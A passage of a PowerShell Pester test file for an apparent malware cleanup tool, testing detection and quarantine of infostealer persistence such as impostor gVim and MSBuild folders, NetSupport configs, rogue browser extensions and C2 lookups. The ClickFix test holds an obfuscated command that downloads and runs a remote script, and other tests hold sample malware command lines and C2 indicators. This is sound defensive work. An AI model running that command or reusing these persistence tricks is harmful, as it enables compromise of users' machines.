        foreach ($path in 'C:\Users\a\AppData\Local\Temp\x.exe', 'C:\Program Files\A\a.exe', 'C:\ProgramData\a.exe', 'C:\ProgramData\A\B\a.exe', '') { Get-ProgramPlace $path | Should -BeNullOrEmpty }
    }

    It 'looks up the domains of the fake games but does not block them' {
        Test-Network -Connections @() -DnsText "gamezklop.cc`nwww.example.com"
        Get-Rules | Should -Be @('GAME-DNS')
        $script:Findings[0].Tier | Should -Be 'Trace'
        foreach ($domain in $script:GameDomains) { $script:KnownC2Domains | Should -Not -Contain $domain }
        $script:KnownC2Domains.Count | Should -Be 27
    }

    It 'takes back a Defender exclusion for the kit' {
        (Get-ExclusionVerdict -Kind Path -Value 'C:\ProgramData\InProcSvr32').Level | Should -Be 'High'
        (Get-ExclusionVerdict -Kind Path -Value 'C:\ProgramData\InProcServer32').Level | Should -BeNullOrEmpty
    }
}

Describe 'What stays after the theft' {

    BeforeAll {
        $script:StayKey = 'HKCU:\Software\MBSR-Stay-' + [guid]::NewGuid().ToString('N')
        $script:SavedEnv = @{ APPDATA = $env:APPDATA; LOCALAPPDATA = $env:LOCALAPPDATA }
        function New-StayFile {
            param([string]$Path, [string]$Text = 'x')
            New-Item -ItemType Directory -Path (Split-Path -Parent $Path) -Force | Out-Null
            [IO.File]::WriteAllText($Path, $Text)
            return $Path
        }
        function New-StayTask {
            param([string]$Name, [string]$Execute, [string]$Arguments = '', [string]$Path = '\')
            [pscustomobject]@{ TaskName = $Name; TaskPath = $Path; Actions = @([pscustomobject]@{ Execute = $Execute; Arguments = $Arguments }) }
        }
        function New-StayProcess {
            param([int]$Id, [int]$Parent, [string]$Name, [string]$Path, [string]$CommandLine = '')
            [pscustomobject]@{ Id = $Id; Parent = $Parent; Name = $Name; Path = $Path; CommandLine = $CommandLine; Started = [datetime]'2026-12-31T10:00:00' }
        }
        function Get-StayRules { @($script:Findings | ForEach-Object { $_.Rule } | Sort-Object) }
    }

    AfterAll { if (Test-Path -LiteralPath $script:StayKey) { Remove-Item -LiteralPath $script:StayKey -Recurse -Force } }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Actions     = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:Declined    = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:StayFolders = New-Object System.Collections.Generic.List[string]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:InstalledPlaces = @()
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:Pc = Join-Path $TestDrive ('pc-' + [guid]::NewGuid().ToString('N'))
        $env:APPDATA = Join-Path $script:Pc 'Roaming'
        $env:LOCALAPPDATA = Join-Path $script:Pc 'Local'
        New-Item -ItemType Directory -Path $env:APPDATA, $env:LOCALAPPDATA -Force | Out-Null
        if (Test-Path -LiteralPath $script:StayKey) { Remove-Item -LiteralPath $script:StayKey -Recurse -Force }
        New-Item -Path $script:StayKey -Force | Out-Null
    }

    AfterEach {
        foreach ($name in $script:SavedEnv.Keys) { Set-Item -LiteralPath "Env:\$name" -Value $script:SavedEnv[$name] }
        $script:InstalledPlaces = $null
    }

    It 'knows a folder with a random name' {
        Test-RandomFolder 'C:\Users\Acer\AppData\Roaming\47a133dcdf88' | Should -BeTrue
        Test-RandomFolder 'C:\ProgramData\1b44a9697e8b' | Should -BeTrue
        Test-RandomFolder (Join-Path $env:APPDATA '47A133DCDF88') | Should -BeTrue
        foreach ($path in 'C:\Users\Acer\AppData\Roaming\202612311530', 'C:\Users\Acer\AppData\Roaming\47a133dcdf8', 'C:\Users\Acer\AppData\Roaming\App\47a133dcdf88',
            'C:\Users\Acer\AppData\Local\Temp\47a133dcdf88', 'D:\Games\47a133dcdf88', 'C:\Users\Acer\AppData\Roaming\Discord', '') { Test-RandomFolder $path | Should -BeFalse -Because $path }
    }

    It 'removes gVim with its changed DLL, and the entry that starts it' {
        $folder = Join-Path $env:APPDATA '47a133dcdf88'
        $program = New-StayFile "$folder\gvim.exe"
        New-StayFile "$folder\vim64.dll" | Out-Null
        $before = Get-FolderHash $folder
        $name = 'MNO Security notification icon DFB3BCDC39ABA2C4F8367334630F37F0'
        New-ItemProperty -LiteralPath $script:StayKey -Name $name -Value $program | Out-Null
        New-ItemProperty -LiteralPath $script:StayKey -Name 'Steam' -Value '"C:\Program Files (x86)\Steam\steam.exe" -silent' | Out-Null

        Test-RunKeys -Keys @($script:StayKey)
        Test-AfterTheft -Bases @($env:APPDATA) -Processes @() -Hosts @() -PolicyKeys @()
        Get-StayRules | Should -Be @('IMPOSTOR-PROGRAM', 'RUN-IMPOSTOR')
        foreach ($finding in $script:Findings) { $finding.Tier | Should -Be 'Fix' }
        @($script:Findings | Where-Object { $_.Rule -eq 'IMPOSTOR-PROGRAM' })[0].Target | Should -Be $folder

        foreach ($finding in $script:Findings.ToArray()) { @('quarantined', 'removed') | Should -Contain (Invoke-Finding $finding).Result }
        Test-Path -LiteralPath $folder | Should -BeFalse
        (Get-Item -LiteralPath $script:StayKey).GetValueNames() | Should -Be 'Steam'
        $script:Findings.Clear(); $script:Targets = @{}
        Test-RunKeys -Keys @($script:StayKey)
        Test-AfterTheft -Bases @($env:APPDATA) -Processes @() -Hosts @() -PolicyKeys @()
        $script:Findings.Count | Should -Be 0

        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        Get-FolderHash $folder | Should -Be $before
        (Get-Item -LiteralPath $script:StayKey).GetValue($name) | Should -Be $program
    }

    It 'removes the entry when an antivirus already took the program' {
        New-ItemProperty -LiteralPath $script:StayKey -Name 'Whatever' -Value 'C:\Users\NotHere\AppData\Roaming\47a133dcdf88\gvim.exe' | Out-Null
        New-ItemProperty -LiteralPath $script:StayKey -Name 'Other' -Value 'C:\Users\NotHere\AppData\Roaming\a7a133dcdf88\tool.exe' | Out-Null
        Test-RunKeys -Keys @($script:StayKey)
        Get-StayRules | Should -Be @('RUN-IMPOSTOR', 'RUN-IMPOSTOR')
        @($script:Findings | Where-Object { $_.Target -like '*Whatever' })[0].Tier | Should -Be 'Fix'
        @($script:Findings | Where-Object { $_.Target -like '*Other' })[0].Tier | Should -Be 'Review'
        $script:Findings[0].Detail | Should -Match 'gone already'
    }

    It 'leaves a Vim alone that somebody unpacked' {
        $folder = Join-Path $env:LOCALAPPDATA 'vim91'
        New-StayFile "$folder\gvim.exe" | Out-Null
        New-StayFile "$folder\vim64.dll" | Out-Null
        New-StayFile "$folder\defaults.vim" | Out-Null
        (Get-StayVerdict $folder).Reason | Should -BeNullOrEmpty
        Remove-Item -LiteralPath "$folder\defaults.vim"
        (Get-StayVerdict $folder).High | Should -BeTrue
    }

    It 'takes the whole made-up project, not only the task' {
        Mock Test-IsScratchFolder { $false }
        $folder = Join-Path $env:APPDATA 'Microsoft\Crypto\TelemetryCollector'
        $script1 = New-StayFile "$folder\TelemetryCollector.wsf" '<job/>'
        foreach ($name in 'TelemetryCollector.csproj', 'TelemetryCollector.sln', 'LICENSE', 'README.md', 'data_64f6048.cache') { New-StayFile "$folder\$name" | Out-Null }
        New-StayFile (Join-Path $env:APPDATA 'Microsoft\Crypto\RSA\S-1-5-21\key') | Out-Null
        Test-ScheduledTasks -Tasks @((New-StayTask 'DeskResolverEngine' 'C:\Windows\System32\wscript.exe' ('//B //NoLogo "' + $script1 + '"')))
        Get-StayRules | Should -Be @('IMPOSTOR-PROGRAM', 'TASK-IMPOSTOR')
        @($script:Findings | Where-Object { $_.Rule -eq 'IMPOSTOR-PROGRAM' })[0].Target | Should -Be $folder

        # In the real case an antivirus had removed the script and left the rest.
        $script:Findings.Clear(); $script:Targets = @{}
        Remove-Item -LiteralPath $script1
        Test-AfterTheft -Bases @($env:APPDATA) -Processes @() -Hosts @() -PolicyKeys @()
        Get-StayRules | Should -Be @('AFTER-FOLDER')
        $script:Findings[0].Target | Should -Be $folder
        $script:Findings[0].Tier | Should -Be 'Fix'
    }

    It 'does not mistake the projects of a developer for it' {
        Mock Test-IsScratchFolder { $false }
        $folder = Join-Path $env:LOCALAPPDATA 'Templates\App'
        New-StayFile "$folder\App.csproj" '<Project><UsingTask TaskName="T" AssemblyFile="Tasks.dll"/></Project>' | Out-Null
        New-StayFile "$folder\build.js" | Out-Null
        New-StayFile "$folder\Tasks.dll" | Out-Null
        Mock Get-SignatureState { 'Valid' }
        (Get-StayVerdict $folder).Reason | Should -BeNullOrEmpty
        Mock Get-SignatureState { 'NotSigned' }
        (Get-StayVerdict $folder).Reason | Should -Match 'Tasks\.dll, which has no valid signature'
        # Outside the places malware can write to, nothing is looked at.
        (Get-StayVerdict 'C:\Windows').Reason | Should -BeNullOrEmpty
    }

    It 'sees MSBuild under another name' {
        $folder = Join-Path $env:LOCALAPPDATA 'Logitech\Device Configuration Helper'
        New-StayFile "$folder\prefetch_2f76.csproj" | Out-Null
        New-StayFile "$folder\prefetch_2f76.exe" | Out-Null
        Mock Get-OriginalName { 'MSBuild.exe' }
        $verdict = Get-StayVerdict $folder
        $verdict.High | Should -BeTrue
        $verdict.Reason | Should -Match 'prefetch_2f76\.exe is MSBuild'
        Rename-Item -LiteralPath "$folder\prefetch_2f76.exe" 'MSBuild.exe'
        (Get-StayVerdict $folder).Reason | Should -BeNullOrEmpty
    }

    It 'reads the real name of the real MSBuild' {
        $tool = Join-Path $env:SystemRoot 'Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe'
        if (-not (Test-Path -LiteralPath $tool)) { Set-ItResult -Skipped -Because 'this Windows has no MSBuild'; return }
        Get-OriginalName $tool | Should -Be 'MSBuild.exe'
        Get-OriginalName (Join-Path $env:SystemRoot 'System32\wscript.exe') | Should -Be 'wscript.exe'
    }

    It 'rates the commands victims found, also when the files are gone' {
        foreach ($command in @(
                'C:\Users\a\AppData\Local\Logitech\Device Configuration Helper\prefetch_2f76.exe /nologo prefetch_2f76.csproj /nr:false',
                '"C:\Users\a\AppData\Local\9zvs7vuz\NovosUpdater.exe" /nologo "C:\Users\a\AppData\Local\9zvs7vuz\NovosUpdater.csproj" /nodereuse:false',
                '"C:\WINDOWS\System32\conhost.exe" --headless cmd.exe /c "C:\Users\a\AppData\Local\Conexant\lite_bootstrap_2.1.7\updater_8219.cmd" /launched',
                '"C:\Users\a\AppData\Roaming\1b44a9697e8b\AutoIt3.exe" "C:\Users\a\AppData\Roaming\1b44a9697e8b\app.asar"')) {
            (Get-CommandRisk $command).Score | Should -BeGreaterThan 4 -Because $command
        }
        foreach ($command in @(
                '"C:\Program Files\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\MSBuild.exe" /nologo App.csproj /nr:false',
                'C:\Windows\System32\cmd.exe /c msbuild /nologo App.csproj',
                '"C:\Program Files\dotnet\dotnet.exe" build App.csproj /nologo',
                'conhost.exe --headless powershell.exe -File C:\Scripts\backup.ps1')) {
            (Get-CommandRisk $command).Score | Should -BeLessThan 5 -Because $command
        }
    }

    It 'finds the hidden AutoIt behind the logon script' {
        $folder = Join-Path $env:APPDATA '1b44a9697e8b'
        $tool = New-StayFile "$folder\AutoIt3.exe"
        $code = New-StayFile "$folder\app.asar"
        Test-LogonHooks -PolicyRoot '' -Hooks @([pscustomobject]@{ Kind = 'LogonScript'; Title = 'Logon script'; Target = 'HKCU:\Environment :: UserInitMprLogonScript'; Command = ('"{0}" "{1}"' -f $tool, $code) })
        Get-StayRules | Should -Be @('IMPOSTOR-PROGRAM', 'LOGON-HOOK')
        foreach ($finding in $script:Findings) { $finding.Tier | Should -Be 'Fix' }
    }

    It 'asks about NetSupport unless it hides' {
        $folder = Join-Path $env:APPDATA 'Portmaster\Backup\Temp\3fa1'
        New-StayFile "$folder\client32.ini" "[Client]`r`nsilent=0`r`nSysTray=1" | Out-Null
        New-StayFile "$folder\client32.exe" | Out-Null
        (Get-StayVerdict $folder).High | Should -BeFalse
        (Get-StayVerdict $folder).Reason | Should -Match 'NetSupport'
        New-StayFile "$folder\client32.ini" "[Client]`r`nsilent=1`r`nSysTray=0" | Out-Null
        (Get-StayVerdict $folder).High | Should -BeTrue
        New-StayFile "$folder\client32.ini" "[Client]" | Out-Null
        Rename-Item -LiteralPath "$folder\client32.exe" 'iron.exe'
        Mock Get-OriginalName { 'client32.exe' }
        (Get-StayVerdict $folder).Reason | Should -Match 'hides under the name iron\.exe'
    }

    It 'finds these folders in the deep sweep too' {
        $top = Join-Path $script:Pc 'Other'
        New-StayFile "$top\a\b\c\d\client32.ini" "silent=1" | Out-Null
        New-StayFile "$top\src\App.csproj" '<Project/>' | Out-Null
        New-StayFile "$top\src\App.wsf.txt" | Out-Null
        Test-DeepSweep -Roots @(@{ Path = $top; Depth = 0 })
        Get-StayRules | Should -Be @('AFTER-FOLDER')
        $script:Findings[0].Target | Should -Be "$top\a\b\c\d"
        # The second look after the cleanup goes back to the same place.
        $script:Findings.Clear(); $script:Targets = @{}
        Test-AfterTheft -Bases @($env:APPDATA) -Processes @() -Hosts @() -PolicyKeys @()
        Get-StayRules | Should -Be @('AFTER-FOLDER')
    }

    It 'removes the malicious browser extension and everything it needs' {
        $place = Join-Path $env:LOCALAPPDATA 'Needle\host'
        New-StayFile "$place\com.filelister.json" '{"name":"com.filelister"}' | Out-Null
        New-StayFile "$place\main.cjs" | Out-Null
        New-StayFile (Join-Path $env:LOCALAPPDATA 'Packages\Extensions\k3j2\manifest.json') '{}' | Out-Null
        New-StayFile (Join-Path $env:LOCALAPPDATA 'Packages\Claude_abc\LocalCache\manifest.json') '{}' | Out-Null
        foreach ($pair in @(@('com.filelister', "$place\com.filelister.json"), @('com.anthropic.claude_browser_extension', "$env:LOCALAPPDATA\Packages\Claude_abc\LocalCache\manifest.json"))) {
            $key = New-Item -Path ($script:StayKey + '\NativeMessagingHosts\' + $pair[0]) -Force
            Set-Item -LiteralPath $key.PSPath -Value $pair[1]
        }
        New-ItemProperty -LiteralPath $script:StayKey -Name 'ExtensionDeveloperModeSettings' -Value 0 -PropertyType DWord | Out-Null

        $hosts = @(Get-BrowserHostEntries -Bases @($script:StayKey + '\NativeMessagingHosts'))
        $hosts.Count | Should -Be 2
        Test-BrowserBackdoor -Hosts $hosts -LocalAppData $env:LOCALAPPDATA -PolicyKeys @($script:StayKey)
        Get-StayRules | Should -Be @('AFTER-FOLDER', 'AFTER-FOLDER', 'AFTER-HOST', 'AFTER-POLICY')
        foreach ($finding in $script:Findings) { $finding.Tier | Should -Be 'Fix' }
        foreach ($finding in $script:Findings.ToArray()) { @('quarantined', 'removed') | Should -Contain (Invoke-Finding $finding).Result }
        @(Get-ChildItem -LiteralPath ($script:StayKey + '\NativeMessagingHosts') | ForEach-Object { $_.PSChildName }) | Should -Be 'com.anthropic.claude_browser_extension'
        Test-Path -LiteralPath $place | Should -BeFalse
        Test-Path -LiteralPath (Join-Path $env:LOCALAPPDATA 'Packages\Claude_abc\LocalCache\manifest.json') | Should -BeTrue
    }

    It 'only asks about the extension policy when nothing else is there' {
        New-ItemProperty -LiteralPath $script:StayKey -Name 'ExtensionDeveloperModeSettings' -Value 0 -PropertyType DWord | Out-Null
        Test-BrowserBackdoor -Hosts @() -LocalAppData $env:LOCALAPPDATA -PolicyKeys @($script:StayKey)
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings.Clear(); $script:Targets = @{}
        Set-ItemProperty -LiteralPath $script:StayKey -Name 'ExtensionDeveloperModeSettings' -Value 1
        Test-BrowserBackdoor -Hosts @() -LocalAppData $env:LOCALAPPDATA -PolicyKeys @($script:StayKey)
        $script:Findings.Count | Should -Be 0
    }

    It 'knows the extension that copies the name of a Google one' {
        Find-BrowserExtensionFamilyHit -NameHint "abc`nGoogle Docs Office`nx" | Should -Match 'Google does not make'
        Find-BrowserExtensionFamilyHit -NameHint "abc`nGoogle Docs Offline`nx" | Should -BeNullOrEmpty
        Find-BrowserExtensionFamilyHit -NameHint "abc`nOffice Editing for Google Docs Office files`nx" | Should -BeNullOrEmpty
    }

    It 'stops the malware inside Windows programs and leaves test browsers alone' {
        $folder = Join-Path $env:APPDATA '47a133dcdf88'
        $program = New-StayFile "$folder\gvim.exe"
        $windows = $env:SystemRoot
        $chrome = 'C:\Program Files\Google\Chrome\Application\chrome.exe'
        $hidden = '"{0}" --no-sandbox --mute-audio --user-data-dir=C:\Users\a\AppData\Local\Temp\q1' -f $chrome
        Test-AfterProcesses -Processes @(
            (New-StayProcess 10 1 'svchost.exe' "$windows\System32\svchost.exe"),
            (New-StayProcess 11 10 'smartscreen.exe' "$windows\System32\smartscreen.exe" 'smartscreen.exe -Embedding'),
            (New-StayProcess 20 1 'gvim.exe' $program),
            (New-StayProcess 21 20 'smartscreen.exe' "$windows\System32\smartscreen.exe"),
            (New-StayProcess 30 1 'MSBuild.exe' "$windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe"),
            (New-StayProcess 31 30 'chrome.exe' $chrome $hidden),
            (New-StayProcess 40 1 'chromedriver.exe' 'C:\tools\chromedriver.exe'),
            (New-StayProcess 41 40 'chrome.exe' $chrome $hidden),
            (New-StayProcess 42 1 'chrome.exe' $chrome ('"' + $chrome + '"')))
        @($script:Findings | Where-Object { $_.Rule -eq 'AFTER-PROCESS' } | ForEach-Object { $_.Data.ProcessId } | Sort-Object) | Should -Be @(20, 21, 31)
        @($script:Findings | Where-Object { $_.Rule -eq 'AFTER-PROCESS' } | ForEach-Object { $_.Action } | Select-Object -Unique) | Should -Be 'StopProcess'
        @($script:Findings | Where-Object { $_.Rule -eq 'AFTER-FOLDER' }).Count | Should -Be 1
    }

    It 'does not trust the number of a parent that ended long ago' {
        $child = New-StayProcess 21 20 'smartscreen.exe' "$env:SystemRoot\System32\smartscreen.exe"
        $parent = New-StayProcess 20 1 'app.exe' 'C:\Users\a\AppData\Local\App\app.exe'
        $parent.Started = $child.Started.AddMinutes(5)
        Test-AfterProcesses -Processes @($parent, $child)
        $script:Findings.Count | Should -Be 0
    }

    It 'asks about a signed program beside a loose DLL, and is sure when it starts with Windows' {
        $folder = Join-Path $env:APPDATA '9f8e7d6c5b4a'
        $program = New-StayFile "$folder\tool.exe"
        New-StayFile "$folder\helper.dll" | Out-Null
        Mock Test-IsSigned { $Path -like '*.exe' }
        Mock Get-SignatureState { 'NotSigned' }
        (Get-StayVerdict $folder).High | Should -BeFalse
        (Get-StayVerdict $folder).Reason | Should -Match 'random name'
        (Get-StartVerdict ('"' + $program + '"')).High | Should -BeTrue
        $script:InstalledPlaces = @($folder.ToLowerInvariant())
        (Get-StayVerdict $folder).Reason | Should -BeNullOrEmpty
    }

    It 'looks at a service and a WMI consumer the same way' {
        $folder = Join-Path $env:APPDATA '47a133dcdf88'
        $program = New-StayFile "$folder\gvim.exe"
        Test-Services -Services @([pscustomobject]@{ Name = 'bad'; State = 'Running'; PathName = $program }, [pscustomobject]@{ Name = 'ok'; State = 'Running'; PathName = 'C:\Windows\system32\svchost.exe -k netsvcs' })
        Get-StayRules | Should -Be @('IMPOSTOR-PROGRAM', 'SERVICE-USERPATH')
        $script:Findings[1].Tier | Should -Be 'Fix'
    }

    It 'uses the addresses only to look, never to block' {
        Test-Network -Connections @([pscustomobject]@{ RemoteAddress = '5.35.33.103'; RemotePort = 443; State = 'Established'; OwningProcess = 999999 }) -DnsText "satalink.click`nwww.example.com"
        Get-StayRules | Should -Be @('AFTER-DNS', 'C2-CONNECTION')
        foreach ($domain in $script:AfterDomains) { $script:KnownC2Domains | Should -Not -Contain $domain }
        foreach ($address in $script:AfterAddresses) { $script:KnownC2 | Should -Not -Contain $address }
        $script:KnownC2Domains.Count | Should -Be 27
        # Programs of other makers that the malware only uses.
        foreach ($hash in '43DC387A1C6FC78179CAEC19E5AFB5D8258D202259021F49C1F1C371A0B53555', '5D69A932A077FEE044B193C28E84564143F5C7E51079AB48E88FEF74AB0B77B7', '8000FFD1F8B32B4B85BE9C3E730874865D949F9359C9A91C4386F4FF32DEB180') { $script:KnownHashes.ContainsKey($hash) | Should -BeFalse }
        foreach ($hash in $script:KnownHashes.Keys) { $hash | Should -Match '^[0-9A-F]{64}$' }
    }

    It 'reads a pasted command that hides its verbs behind wildcards' {
        $verdict = Get-ClickFixVerdict -Text 'powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "& (gcm ir*m) https://a1.example/install.ps1 | & (gcm i*x)"'
        $verdict.Match | Should -BeTrue
        $verdict.Reasons -join ';' | Should -Match 'wildcard'
        (Get-ClickFixVerdict -Text 'gcm *item*').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'Get-Command -Name Get-Child* | Select Name').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'irm https://example.com/data.json | ConvertTo-Json').Match | Should -BeFalse
    }

    It 'counts PavinLoader as a stealer in the history of Defender' {
        'Trojan:Win32/PavinLoader.E!MTB' | Should -Match $script:StealerThreats
        'PUA:Win32/uTorrent' | Should -Not -Match $script:StealerThreats
    }
}

Describe 'Corrections in 4.2.0' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:InfectionStart = $null
    }

    It 'checks the signature of a program below a user name with a space' {
        $folder = Join-Path $TestDrive 'John Smith\AppData\Local\App'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        $program = Join-Path $folder 'app.exe'
        Set-Content -LiteralPath $program -Value 'x'
        Mock Test-IsSigned { $true }
        $task = [pscustomobject]@{ TaskName = 'Updater'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = $program; Arguments = '--check' }) }
        Test-ScheduledTasks -Tasks @($task)
        $script:Findings.Count | Should -Be 0
        Mock Test-IsSigned { $false }
        Test-ScheduledTasks -Tasks @($task)
        $script:Findings.Count | Should -Be 1
    }

    It 'finds a COM server below a user name with a space' {
        $key = 'HKCU:\Software\MBSR-Com-' + [guid]::NewGuid().ToString('N')
        try {
            $server = New-Item -Path ($key + '\{11111111-2222-3333-4444-555555555555}\InprocServer32') -Force
            Set-Item -LiteralPath $server.PSPath -Value 'C:\Users\John Smith\AppData\Local\Temp\x.dll'
            Test-ComHijacks -Root $key
            @($script:Findings | ForEach-Object { $_.Rule }) | Should -Be 'COM-TEMP'
            $script:Findings[0].Detail | Should -Match 'x\.dll'
        } finally { Remove-Item -LiteralPath $key -Recurse -Force }
    }

    It 'looks at a bad task that hides between those of Windows' {
        $bad  = [pscustomobject]@{ TaskName = 'Sync'; TaskPath = '\Microsoft\Windows\Maintenance\'; Actions = @([pscustomobject]@{ Execute = 'wscript.exe'; Arguments = '//B "C:\Users\a\AppData\Roaming\x\y.vbs"' }) }
        $good = [pscustomobject]@{ TaskName = 'Windows Defender Cache Maintenance'; TaskPath = '\Microsoft\Windows\Windows Defender\'; Actions = @([pscustomobject]@{ Execute = 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpCmdRun.exe'; Arguments = '-IdleTask' }) }
        $odd  = [pscustomobject]@{ TaskName = 'Tool'; TaskPath = '\Microsoft\Office\'; Actions = @([pscustomobject]@{ Execute = 'C:\Users\a\AppData\Local\Office\t.exe'; Arguments = '' }) }
        Test-ScheduledTasks -Tasks @($bad, $good, $odd)
        @($script:Findings | ForEach-Object { $_.Target }) | Should -Be '\Microsoft\Windows\Maintenance\Sync'
    }

    It 'asks WMI for a name with a quote or a backslash in it' {
        Get-WmiNameFilter "O'Brien" | Should -Be "Name='O\'Brien'"
        Get-WmiNameFilter 'a\b' | Should -Be "Name='a\\b'"
    }

    It 'takes only the trigger that belongs to the consumer' {
        function New-Binding($consumer, $filter) { [pscustomobject]@{ Consumer = [pscustomobject]@{ Name = $consumer }; Filter = [pscustomobject]@{ Name = $filter } } }
        $all = @((New-Binding 'Update' 'Timer'), (New-Binding 'Update' 'Shared'), (New-Binding 'UpdateOther' 'Shared'), (New-Binding 'SCM Event Log Consumer' 'SCM Event Log Filter'))
        $split = Split-WmiBinding -Bindings $all -Name 'Update'
        $split.Mine.Count | Should -Be 2
        $split.Filters | Should -Be 'Timer'
        (Split-WmiBinding -Bindings @() -Name 'Update').Mine.Count | Should -Be 0
    }

    It 'leaves out its own folder and nothing beside it' {
        $script:QuietPaths | Should -Contain $scriptPath
        $saved = $script:QuietPaths
        try {
            $script:QuietPaths = @('C:\Users\a\AppData\Local\Temp\opencode')
            Test-QuietPath 'C:\Users\a\AppData\Local\Temp\opencode' | Should -BeTrue
            Test-QuietPath 'C:\Users\a\AppData\Local\Temp\opencode\x\y.ps1' | Should -BeTrue
            Test-QuietPath 'C:\Users\a\AppData\Local\Temp\opencode-setup.exe' | Should -BeFalse
        } finally { $script:QuietPaths = $saved }
    }

    It 'does not skip Downloads when it was unpacked straight into it' {
        $folder = Join-Path $TestDrive 'Downloads'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        Copy-Item -LiteralPath $scriptPath -Destination $folder
        $line = '. ''{0}''; "$(Test-QuietPath ''{1}'')|$(Test-QuietPath ''{0}'')"' -f (Join-Path $folder (Split-Path -Leaf $scriptPath)), (Join-Path $folder 'S836.ps1')
        $shell = [PowerShell]::Create()
        try { [string]$shell.AddScript($line).Invoke()[0] | Should -Be 'False|True' } finally { $shell.Dispose() }
    }

    It 'follows the person who is signed in, not the one who typed the password' {
        Enter-Account 'S-1-5-18' | Should -BeFalse
        Enter-Account '..\..\x' | Should -BeFalse
        Enter-Account 'S-1-5-21-1-2-3-1001' | Should -BeFalse
        Get-UserHive | Should -Be 'HKEY_CURRENT_USER'
        Get-RegPath 'HKCU:\Software\X' | Should -Be 'HKEY_CURRENT_USER\Software\X'
        Get-UserFolder 'Desktop' | Should -Be ([Environment]::GetFolderPath('Desktop'))

        # The switch changes the whole process, so it is tried in another one.
        $sid = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
        $file = Join-Path $TestDrive 'account.ps1'
        Set-Content -LiteralPath $file -Value @"
. '$scriptPath'
`$done = Enter-Account '$sid'
`$other = [PowerShell]::Create()
`$second = [string]`$other.AddScript(". '$scriptPath'; (Get-PSDrive HKCU).Root").Invoke()[0]
@(`$done, (Get-PSDrive HKCU).Root, (Get-RegPath 'HKCU:\Software\X'), `$second, (Test-Path -LiteralPath 'HKCU:\Software\Microsoft'), (Get-UserFolder 'Startup')) -join '|'
"@
        $answer = [string](& powershell.exe -NoProfile -ExecutionPolicy Bypass -File $file | Select-Object -Last 1)
        $parts = $answer.Split('|')
        $parts[0] | Should -Be 'True'
        $parts[1] | Should -Be "HKEY_USERS\$sid"
        $parts[2] | Should -Be "HKEY_USERS\$sid\Software\X"
        $parts[3] | Should -Be "HKEY_USERS\$sid"
        $parts[4] | Should -Be 'True'
        $parts[5] | Should -Match 'Startup$'
    }

    It 'says which game was started just before the infection' {
        $folder = Join-Path $TestDrive ('g-' + [guid]::NewGuid().ToString('N'))
        $then = [datetime]'2026-11-30T17:38:00'
        New-Item -ItemType Directory -Path "$folder\RenPy\CoolStory-1712345678", "$folder\RenPy\OldFriend-1512345678", "$folder\Down" -Force | Out-Null
        (Get-Item -LiteralPath "$folder\RenPy\OldFriend-1512345678").CreationTime = $then.AddMonths(-5)
        (Get-Item -LiteralPath "$folder\RenPy").CreationTime = $then.AddMonths(-5)
        (Get-Item -LiteralPath "$folder\RenPy\CoolStory-1712345678").CreationTime = $then.AddMinutes(-2)
        Mock Get-InfectionStart { $then }
        Test-Origin -Folders @("$folder\Down") -GameData "$folder\RenPy"
        @($script:Findings | ForEach-Object { $_.Rule }) | Should -Be 'ORIGIN-GAME'
        $script:Findings[0].Detail | Should -Match '"CoolStory".+30 November 2026, 17:36'
        $script:Findings[0].Removable | Should -BeFalse
        $script:InfectionStart = $null
    }
}

Describe 'How it got in' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Actions     = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:Declined    = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:InfectionStart = $null
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'

        $script:Folder = Join-Path $TestDrive ('d-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $script:Folder | Out-Null
        $script:Bad = Join-Path $script:Folder 'S836.ps1'
        Set-Content -LiteralPath $script:Bad -Value 'x'
        $script:Then = [datetime]'2026-12-03T21:40:00'
        (Get-Item -LiteralPath $script:Bad).CreationTime = $script:Then
        function New-Download {
            param([string]$Name, [int]$Minutes, [string]$Zone = '')
            $path = Join-Path $script:Folder $Name
            Set-Content -LiteralPath $path -Value 'x'
            if ($Zone) { Set-Content -LiteralPath $path -Stream 'Zone.Identifier' -Value $Zone }
            (Get-Item -LiteralPath $path).CreationTime = $script:Then.AddMinutes(-$Minutes)
        }
        function Add-Bad { Add-Finding -Rule 'LOADER-SCRIPT' -Severity High -Category File -Title 't' -Target $script:Bad -Removable -Action 'Quarantine' }
    }

    AfterAll { $script:InfectionStart = $null }

    It 'says when the malware arrived and which download came before it' {
        New-Download 'CoolGame.zip' 9 "[ZoneTransfer]`r`nZoneId=3`r`nReferrerUrl=https://downloads.example/secret?token=abc`r`nHostUrl=https://cdn.example/x"
        New-Download 'old.zip' 900
        New-Download 'later.zip' -30
        New-Download 'photo.jpg' 5
        Add-Bad
        Test-Origin -Folders @($script:Folder)
        $script:InfectionStart | Should -Be $script:Then
